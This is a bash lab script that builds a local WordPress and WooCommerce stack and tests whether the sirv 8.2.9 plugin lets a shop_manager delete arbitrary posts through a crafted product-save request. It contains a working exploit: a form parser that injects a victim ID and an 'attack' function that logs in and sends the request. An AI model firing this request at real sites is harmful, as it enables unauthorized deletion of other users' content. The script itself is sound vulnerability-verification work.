#!/usr/bin/env bash
# L3 lab: sirv product save -> wp_delete_attachment() on an attacker-chosen ID.
#
# Usage:  bash run-sirv-l3.sh /path/to/sirv.zip
#
# Starts its own Docker stack on 127.0.0.1:7005 (WordPress 7.2 / PHP 8.3, latest WooCommerce from wordpress.org,
# sirv from YOUR zip). Makes HTTP requests as each role, prints a verdict, and leaves the stack up.
# Re-running removes its own stack first.
#
# Chain under test (sirv 8.2.9):
#   woocommerce_process_product_meta -> Woo::save_sirv_gallery_data (no capability check)
#   -> save_sirv_product_image: sirv_woo_product_image empty and sirv_woo_product_image_attachment_id set
#   -> SirvProdImageHelper::remove_attachment() -> wp_delete_attachment($that_id)
# The hook is registered only when option SIRV_WOO_SHOW_SIRV_GALLERY = show. This script sets it.
#
# Open question this answers: does wp_delete_attachment() delete an ordinary post (a draft), or only attachments?
#
# Exit codes: 0 = bug confirmed, 1 = not confirmed or inconclusive, 2 = a control failed.
set -euo pipefail

ZIP="${1:?usage: bash run-sirv-l3.sh /path/to/sirv.zip}"
[ -f "$ZIP" ] || { echo "zip not found: $ZIP"; exit 1; }
DIR="$(cd "$(dirname "$0")" && pwd)"
WORK="$DIR/work"
SITE="http://127.0.0.1:7005"
WP_IMAGE="${WP_IMAGE:-wordpress:7.2-php8.3-apache}"
export COMPOSE_PROJECT_NAME=sirv-l3
ADMIN_PASS='AdminPass!2026'
SHOP_PASS='ShopPass!2026'
SUB_PASS='SubPass!2026'
TAG="$RANDOM$RANDOM"

echo "==> 0. Unpack the zip (untrusted: unzip only, never run anything from it)"
if [ -f "$WORK/docker-compose.yml" ]; then
  docker compose -p sirv-l3 -f "$WORK/docker-compose.yml" down -v >/dev/null 2>&1 || true
fi
rm -rf "$WORK"; mkdir -p "$WORK/unzip"; chmod 755 "$WORK"
unzip -q "$ZIP" -d "$WORK/unzip"
SIRV_SRC="$(dirname "$(find "$WORK/unzip" -maxdepth 3 -name sirv.php | head -1)")"
[ -d "$SIRV_SRC/plugdata" ] || { echo "no sirv.php with plugdata/ found in the zip"; exit 1; }
grep -q 'Stable tag: 8.2.9' "$SIRV_SRC/readme.txt" 2>/dev/null \
  || echo "WARNING: zip is not sirv 8.2.9. Line numbers and results may differ."

COMPOSE=(docker compose -p sirv-l3 -f "$WORK/docker-compose.yml")
cat > "$WORK/docker-compose.yml" <<YAML
services:
  db:
    image: mysql:8.0
    environment: {MYSQL_ROOT_PASSWORD: root, MYSQL_DATABASE: wordpress, MYSQL_USER: wp, MYSQL_PASSWORD: wp}
    volumes: ["db:/var/lib/mysql"]
  wordpress:
    image: ${WP_IMAGE}
    depends_on: [db]
    ports: ["127.0.0.1:7005:80"]
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: wp, WORDPRESS_DB_PASSWORD: wp, WORDPRESS_DB_NAME: wordpress}
volumes:
  db:
YAML

# Form reader for the product edit page. Pulls the nonces and builds the save body.
cat > "$WORK/parse_form.py" <<'PY'
import html.parser, sys, urllib.parse

class FormReader(html.parser.HTMLParser):
    def __init__(self):
        super().__init__()
        self.in_post_form = False
        self.fields = {}
    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form" and a.get("id") == "post":
            self.in_post_form = True
        elif tag == "input" and self.in_post_form:
            name = a.get("name")
            if name and name not in self.fields:
                self.fields[name] = a.get("value", "")
    def handle_endtag(self, tag):
        if tag == "form":
            self.in_post_form = False

target, product_id, title = sys.argv[1], sys.argv[2], sys.argv[3]
reader = FormReader()
reader.feed(sys.stdin.read())
needed = ["_wpnonce", "woocommerce_meta_nonce"]
missing = [n for n in needed if n not in reader.fields]
if missing:
    sys.exit("missing fields: " + ", ".join(missing))
body = {n: reader.fields[n] for n in needed}
body.update({
    "action": "editpost",
    "post_ID": product_id,
    "post_type": "product",
    "post_status": "publish",
    "original_post_status": "publish",
    "post_title": title,
    # The attack: empty product image, attachment ID of the victim.
    "sirv_woo_product_image": "",
    "sirv_woo_product_image_attachment_id": target,
})
print(urllib.parse.urlencode(body))
PY

echo "==> 1. Start the stack"
for cid in $(docker ps -aq --filter publish=7005); do
  case "$(docker inspect -f '{{.Config.Image}}' "$cid")" in
    wordpress:*) docker rm -f "$cid" >/dev/null ;;
    *) echo "port 7005 is used by another container ($cid). Stop it, then rerun."; exit 1 ;;
  esac
done
"${COMPOSE[@]}" up -d
for _ in $(seq 60); do
  "${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 && break
  sleep 2
done
sleep 5
wpcli() { "${COMPOSE[@]}" exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
"${COMPOSE[@]}" exec -T wordpress bash -c 'curl -sfLo /usr/local/bin/wp https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && chmod +x /usr/local/bin/wp' </dev/null

echo "==> 2. WordPress, WooCommerce, sirv"
for i in 1 2 3 4 5; do   # the first attempt can race the database
  wpcli core install --url="$SITE" --title=Lab --admin_user=admin --admin_password="$ADMIN_PASS" \
    --admin_email=admin@lab.test --skip-email && break
  [ "$i" -lt 5 ] || { echo "core install failed"; exit 1; }
  sleep 5
done
wpcli plugin install woocommerce --activate
"${COMPOSE[@]}" cp "$SIRV_SRC" wordpress:/var/www/html/wp-content/plugins/sirv
"${COMPOSE[@]}" exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/plugins/sirv </dev/null
wpcli plugin activate sirv
wpcli option update SIRV_WOO_SHOW_SIRV_GALLERY show
echo "    preflight (informational): hook visible to wp-cli = $(wpcli eval 'echo has_action("woocommerce_process_product_meta", array("Woo","save_sirv_gallery_data")) ? "yes" : "no";' 2>/dev/null || echo error)"

echo "==> 3. Users, product, victims"
wpcli user create shopmgr shop@lab.test --role=shop_manager --user_pass="$SHOP_PASS" >/dev/null
wpcli user create subscr sub@lab.test --role=subscriber --user_pass="$SUB_PASS" >/dev/null
SHOP_ID="$(wpcli user get shopmgr --field=ID)"
PROD="$(wpcli post create --post_type=product --post_status=publish --post_title="LAB-PRODUCT-$TAG" --post_author=1 --porcelain)"
PAGE="$(wpcli post create --post_type=page --post_status=publish --post_title="VICTIM-PAGE-$TAG" --post_author=1 --porcelain)"
T1="$(wpcli post create --post_type=post --post_status=draft --post_title="VICTIM-DRAFT-T1-$TAG" --post_author=1 --porcelain)"
T2="$(wpcli post create --post_type=attachment --post_status=inherit --post_title="VICTIM-MEDIA-T2-$TAG" --post_author=1 --porcelain)"
T3="$(wpcli post create --post_type=post --post_status=draft --post_title="VICTIM-DRAFT-T3-$TAG" --post_author=1 --porcelain)"
T4="$(wpcli post create --post_type=post --post_status=draft --post_title="VICTIM-DRAFT-T4-$TAG" --post_author=1 --porcelain)"
echo "    product=$PROD page=$PAGE draft-T1=$T1 attachment-T2=$T2 draft-T3=$T3 draft-T4=$T4 shop_manager=$SHOP_ID"

echo "==> 4. Controls: can shop_manager delete these under WordPress's own capabilities? (expected: no)"
for spec in "draft:$T1" "page:$PAGE" "attachment:$T2"; do
  kind="${spec%%:*}"; id="${spec#*:}"
  can="$(wpcli eval "wp_set_current_user($SHOP_ID); echo current_user_can('delete_post', $id) ? 'yes' : 'no';")"
  echo "    shop_manager delete_post on $kind $id: $can"
done

# attack LABEL LOGIN PASSWORD TARGET_ID
# Sets RESULT (what happened to the request) and AFTER (post_status of the target, or "gone").
attack() {
  local label="$1" user="$2" pass="$3" target="$4" jar edit code
  jar="$WORK/jar-$label.txt"; edit="$WORK/edit-$label.html"
  rm -f "$jar"
  curl -s -c "$jar" -o /dev/null -X POST "$SITE/wp-login.php" \
    --data-urlencode "log=$user" --data-urlencode "pwd=$pass" \
    -d "wp-submit=Log In" -d "redirect_to=$SITE/wp-admin/" -d "testcookie=1"
  curl -s -b "$jar" -o "$edit" "$SITE/wp-admin/post.php?post=$PROD&action=edit"
  if grep -q "not allowed to edit" "$edit"; then
    RESULT="denied (edit page refused)"
  elif python3 -I "$WORK/parse_form.py" "$target" "$PROD" "LAB-PRODUCT-$TAG" < "$edit" \
         > "$WORK/body-$label.txt" 2> "$WORK/parse-$label.err"; then
    code="$(curl -s -b "$jar" -o "$WORK/resp-$label.html" -w '%{http_code}' -X POST \
      "$SITE/wp-admin/post.php" --data "$(cat "$WORK/body-$label.txt")")"
    RESULT="request sent (HTTP $code)"
  else
    RESULT="ERROR: edit form not parsed as $user ($(cat "$WORK/parse-$label.err"))"
  fi
  AFTER="$(wpcli post get "$target" --field=post_status 2>/dev/null || true)"
  [ -n "$AFTER" ] || AFTER="gone"
}

echo "==> 5. Requests"
attack t4 admin "$ADMIN_PASS" "$T4"
echo "    POSITIVE CONTROL admin -> draft $T4: $RESULT. Victim now: $AFTER (expected: changed)"
A4="$AFTER"
attack t1 shopmgr "$SHOP_PASS" "$T1"
echo "    shop_manager -> draft $T1 (not an attachment): $RESULT. Victim now: $AFTER (before: draft)"
A1="$AFTER"
attack t2 shopmgr "$SHOP_PASS" "$T2"
echo "    shop_manager -> attachment $T2 (admin's media): $RESULT. Victim now: $AFTER (before: inherit)"
A2="$AFTER"
attack t3 subscr "$SUB_PASS" "$T3"
echo "    CONTROL subscriber -> draft $T3: $RESULT. Victim now: $AFTER (expected: denied, unchanged)"
A3="$AFTER"

echo "==> 6. Verdict"
if [ "$A4" = "draft" ]; then
  echo "INCONCLUSIVE: the admin positive control did not change its draft. The request format or WordPress core"
  echo "behaviour differs from the plan. Read $WORK/resp-t4.html and $WORK/body-t4.txt before trusting any BUG result."
  exit 1
fi
if [ "$A3" != "draft" ]; then
  echo "CONTROL FAILED: the subscriber changed a victim. Check the role setup before trusting any result."
  exit 2
fi
if [ "$A1" != "draft" ]; then
  echo "CONFIRMED: shop_manager removed a non-attachment post ($T1, now: $A1) through the sirv product save."
  exit 0
fi
if [ "$A2" != "inherit" ]; then
  echo "CONFIRMED: shop_manager removed another user's attachment ($T2, now: $A2) through the sirv product save."
  echo "Non-attachment posts were NOT removed, so the impact is limited to attachments."
  exit 0
fi
echo "NOT CONFIRMED on this build: shop_manager's requests did not remove either victim."
echo "Check $WORK/resp-t1.html and $WORK/resp-t2.html, and the sirv version in the zip."
exit 1